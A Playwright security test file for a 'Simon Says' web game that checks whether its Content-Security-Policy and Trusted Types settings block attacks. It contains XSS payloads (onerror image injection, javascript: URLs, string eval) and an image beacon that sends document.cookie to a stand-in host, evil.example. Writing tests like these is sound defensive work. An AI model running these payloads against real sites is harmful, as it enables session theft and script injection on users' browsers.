import { test, expect } from '@playwright/test';
import fs from 'node:fs';
import path from 'node:path';
import {
  watchPokeball,
  waitForTurn,
  tapPads,
  wrongColor,
  openInstalled,
  withSwappedFile,
  DIST,
} from './helpers.js';

// Collect CSP and Trusted Types violations from the moment the page starts.
test.beforeEach(async ({ page }) => {
  await page.addInitScript(() => {
    window.__violations = [];
    document.addEventListener(
      'securitypolicyviolation',
      (e) => window.__violations.push(`${e.violatedDirective} ${e.blockedURI}`),
      true
    );
  });
});

const violations = (page) => page.evaluate(() => window.__violations.splice(0));

test('CSP and referrer policy come right after <meta charset>', async ({
  page,
}) => {
  await page.goto('./');
  const head = await page.evaluate(() =>
    [...document.head.children]
      .slice(0, 3)
      .map((el) => el.outerHTML.slice(0, 60))
  );
  expect(head[0]).toContain('charset');
  expect(head[1]).toContain('Content-Security-Policy');
  expect(head[2]).toContain('no-referrer');
});

test('normal play causes zero CSP or Trusted Types violations', async ({
  page,
}) => {
  await openInstalled(page); // service worker registration passes Trusted Types
  await watchPokeball(page);
  await page.click('#start');
  let seq = await waitForTurn(page);
  await tapPads(page, seq);
  seq = await waitForTurn(page);
  await page.click(`.pad-btn[data-color="${wrongColor(seq[0])}"]`);
  await page.keyboard.press('Enter'); // Save on Game Over: dialog form submit
  await expect(page.locator('#scores')).toBeVisible(); // opens a task later
  await page.keyboard.press('Escape'); // close High scores
  await page.click('#help');
  await page.keyboard.press('Escape');
  await page.click('#mute');
  expect(await violations(page)).toEqual([]);
});

// Each attack runs in the page. It must either throw or be reported as a
// violation, and must never set window.__pwned.
const ATTACKS = {
  'inline <script> injected into the page': () => {
    const s = document.createElement('script');
    s.textContent = 'window.__pwned = true';
    document.body.append(s);
  },
  'innerHTML with an onerror payload (DOM XSS)': () => {
    document.getElementById('status').innerHTML =
      '<img src=x onerror="window.__pwned=true">';
  },
  'insertAdjacentHTML payload': () => {
    document.body.insertAdjacentHTML(
      'beforeend',
      '<img src=x onerror="window.__pwned=true">'
    );
  },
  'document.write payload': () => {
    document.write('<script>window.__pwned=true</' + 'script>');
  },
  'script from another origin': () => {
    const s = document.createElement('script');
    s.src = 'https://evil.example/x.js';
    document.body.append(s);
  },
  'setTimeout with a string': () => setTimeout('window.__pwned=true', 0),
  'javascript: URL': () => {
    const a = document.createElement('a');
    a.href = 'javascript:window.__pwned=true';
    document.body.append(a);
    a.click();
  },
  'image beacon to another origin (exfiltration)': () => {
    new Image().src = `https://evil.example/leak?d=${encodeURIComponent(document.cookie)}`;
  },
  // Targets below really exist, so without the CSP the request would succeed
  // and set __pwned. Only the security controls can make these tests pass.
  'fetch to another origin (exfiltration)': async () => {
    // 127.0.0.1 is a different origin from localhost, and it is reachable
    await fetch('http://127.0.0.1:4173/simon_app/manifest.webmanifest', {
      mode: 'no-cors',
    });
    window.__pwned = true;
  },
  'stylesheet from another origin': () => {
    const l = document.createElement('link');
    l.rel = 'stylesheet';
    l.href = 'https://evil.example/x.css';
    document.head.append(l);
  },
  '<base> tag hijack': () => {
    const b = document.createElement('base');
    b.href = 'https://evil.example/';
    document.head.prepend(b);
    if (document.baseURI.startsWith('https://evil')) window.__pwned = true;
  },
  'register a rogue service worker': async () => {
    // a real file, but not the exact URL the Trusted Types policy approves
    await navigator.serviceWorker.register('/simon_app/sw.js?rogue=1', {
      scope: '/simon_app/',
    });
    window.__pwned = true;
  },
};

for (const [name, attack] of Object.entries(ATTACKS)) {
  test(`blocks: ${name}`, async ({ page }) => {
    await page.goto('./');
    const result = await page.evaluate(async (src) => {
      try {
        await (0, eval)(`(${src})`)();
        await new Promise((r) => setTimeout(r, 400));
        return { threw: false, pwned: !!window.__pwned };
      } catch {
        await new Promise((r) => setTimeout(r, 200));
        return { threw: true, pwned: !!window.__pwned };
      }
    }, attack.toString());
    const reported = await violations(page);
    expect(result.pwned).toBe(false);
    expect(result.threw || reported.length > 0).toBe(true);
  });
}

test.describe('attacks from a compromised same-origin script', () => {
  test.skip(
    ({ isMobile }) => isMobile,
    'writes into dist; desktop run covers it'
  );

  test('cannot eval, build functions from strings, or inject HTML', async ({
    browser,
  }) => {
    const attacker = `
      window.__results = {};
      const run = (name, fn) => {
        try { fn(); window.__results[name] = window.__pwned ? 'EXECUTED' : 'no effect'; }
        catch (e) { window.__results[name] = 'blocked'; }
        window.__pwned = undefined;
      };
      run('eval', () => eval('window.__pwned = true'));
      run('indirect eval', () => (0, eval)('window.__pwned = true'));
      run('new Function', () => new Function('window.__pwned = true')());
      run('innerHTML', () => { document.body.innerHTML += '<img src=x onerror="window.__pwned=true">'; });
    `;
    const html = fs
      .readFileSync(path.join(DIST, 'index.html'), 'utf8')
      .replace(
        '</body>',
        '<script src="/simon_app/__attacker.js"></script></body>'
      );
    fs.writeFileSync(path.join(DIST, '__attacker.js'), attacker);
    fs.writeFileSync(path.join(DIST, '__attack.html'), html);
    // no service worker, so the test page isn't swapped for the cached index.html
    const context = await browser.newContext({ serviceWorkers: 'block' });
    try {
      const page = await context.newPage();
      await page.goto('./__attack.html');
      await expect
        .poll(() => page.evaluate(() => window.__results))
        .toBeTruthy();
      const results = await page.evaluate(() => window.__results);
      expect(results).toEqual({
        eval: 'blocked',
        'indirect eval': 'blocked',
        'new Function': 'blocked',
        innerHTML: 'blocked',
      });
    } finally {
      await context.close();
      fs.rmSync(path.join(DIST, '__attacker.js'), { force: true });
      fs.rmSync(path.join(DIST, '__attack.html'), { force: true });
    }
  });
});

test.describe('service worker kill switch', () => {
  test.skip(
    ({ isMobile }) => isMobile,
    'swaps dist/sw.js; desktop run covers it'
  );

  test('unregisters itself, deletes every cache, and the game still loads', async ({
    page,
  }) => {
    await openInstalled(page);
    expect(
      await page.evaluate(() => caches.keys().then((k) => k.length))
    ).toBeGreaterThan(0);
    const killSwitch = fs.readFileSync(
      path.resolve('security/sw-kill-switch.js'),
      'utf8'
    );
    await withSwappedFile(
      'sw.js',
      () => killSwitch,
      async () => {
        await page.evaluate(() =>
          navigator.serviceWorker.getRegistration().then((r) => r.update())
        );
        await expect
          .poll(
            () =>
              page.evaluate(() =>
                navigator.serviceWorker.getRegistrations().then((r) => r.length)
              ),
            {
              timeout: 20_000,
            }
          )
          .toBe(0);
        await expect
          .poll(() => page.evaluate(() => caches.keys().then((k) => k.length)))
          .toBe(0);
        await expect(page).toHaveTitle('Simon Says');
        expect(
          await page.evaluate(() => navigator.serviceWorker.controller)
        ).toBeNull();
      }
    );
  });
});
